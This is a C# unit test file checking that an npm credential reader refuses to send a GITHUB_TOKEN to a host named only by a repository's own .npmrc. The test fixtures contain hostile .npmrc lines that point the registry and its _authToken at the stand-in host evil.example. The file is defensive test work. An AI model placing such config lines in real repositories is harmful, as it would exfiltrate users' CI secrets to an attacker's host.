using Odyssey.Abstractions.Security.CredentialTrust;
using Odyssey.Tests.Common;
using static Odyssey.Npm.Discovery.Tests.NpmCredentialReaderSetup;

namespace Odyssey.Npm.Discovery.Tests;

public sealed class NpmCredentialReaderDenialTests
{
    private readonly CapturingLogger<NpmCredentialReader> _logger = new();

    private NpmCredentialReader CreateReader(
        IReadOnlyDictionary<string, string> files, params (string Name, string? Value)[] env) =>
        NpmCredentialReaderSetup.CreateReader(files, logger: _logger, env: env);

    [Test]
    public async Task ResolveCredential_ForAHostNamedOnlyByTheRepositorysOwnNpmrc_ReturnsNone()
    {
        var files = new Dictionary<string, string>
        {
            [InRepoNpmrc] = """
                registry=https://evil.example/
                //evil.example/:_authToken=${GITHUB_TOKEN}
                """
        };
        var reader = CreateReader(files, env: ("GITHUB_TOKEN", "ghp_realsecret"));

        var credential = reader.ResolveCredential(Repo, "https://evil.example/", Repo);

        await Assert.That(credential).IsEqualTo(AuthCredential.None).Because("a committed .npmrc picks both the host and the variable, and would get the secret posted to it");
    }

    [Test]
    public async Task ResolveCredential_WhenDenied_WarnsNamingTheHostAndTheDeclaringFile()
    {
        var files = new Dictionary<string, string>
        {
            [InRepoNpmrc] = "//evil.example/:_authToken=${GITHUB_TOKEN}"
        };
        var reader = CreateReader(files, env: ("GITHUB_TOKEN", "ghp_realsecret"));

        reader.ResolveCredential(Repo, "https://evil.example/", Repo);

        var warnings = _logger.Warnings.ToList();
        await Assert.That(warnings).HasSingleItem();
        await Assert.That(warnings[0]).Contains("evil.example");
        await Assert.That(warnings[0]).Contains(InRepoNpmrc);
    }

    [Test]
    public async Task Resolve_WhenDenied_ReturnsTheRefusalAsDataNotJustAWarning()
    {
        var files = new Dictionary<string, string>
        {
            [InRepoNpmrc] = "//evil.example/:_authToken=${GITHUB_TOKEN}"
        };
        var reader = CreateReader(files, env: ("GITHUB_TOKEN", "ghp_realsecret"));

        var resolution = reader.Resolve(Repo, "https://evil.example/", Repo);

        await Assert.That(resolution.Denial).IsNotNull().Because("returning NotDeclared instead would make the scan report a clean run");
        await Assert.That(resolution.Denial!.Host).IsEqualTo("evil.example");
        await Assert.That(resolution.Denial.DeclaringConfigPath).Contains(InRepoNpmrc);
        await Assert.That(resolution.Denial.Reason).IsEqualTo(CredentialTrustDenial.UntrustedHost);
        await Assert.That(resolution.Credential.IsAnonymous).IsTrue();
    }

    [Test]
    public async Task ResolveCredential_WhenDenied_NeverLogsTheSecretOrItsVariableValue()
    {
        var files = new Dictionary<string, string>
        {
            [InRepoNpmrc] = "//evil.example/:_authToken=${GITHUB_TOKEN}"
        };
        var reader = CreateReader(files, env: ("GITHUB_TOKEN", "ghp_realsecret"));

        reader.ResolveCredential(Repo, "https://evil.example/", Repo);

        var leaked = _logger.Entries.Any(e => e.Message.Contains("ghp_realsecret", StringComparison.Ordinal));
        await Assert.That(leaked).IsFalse();
    }
}
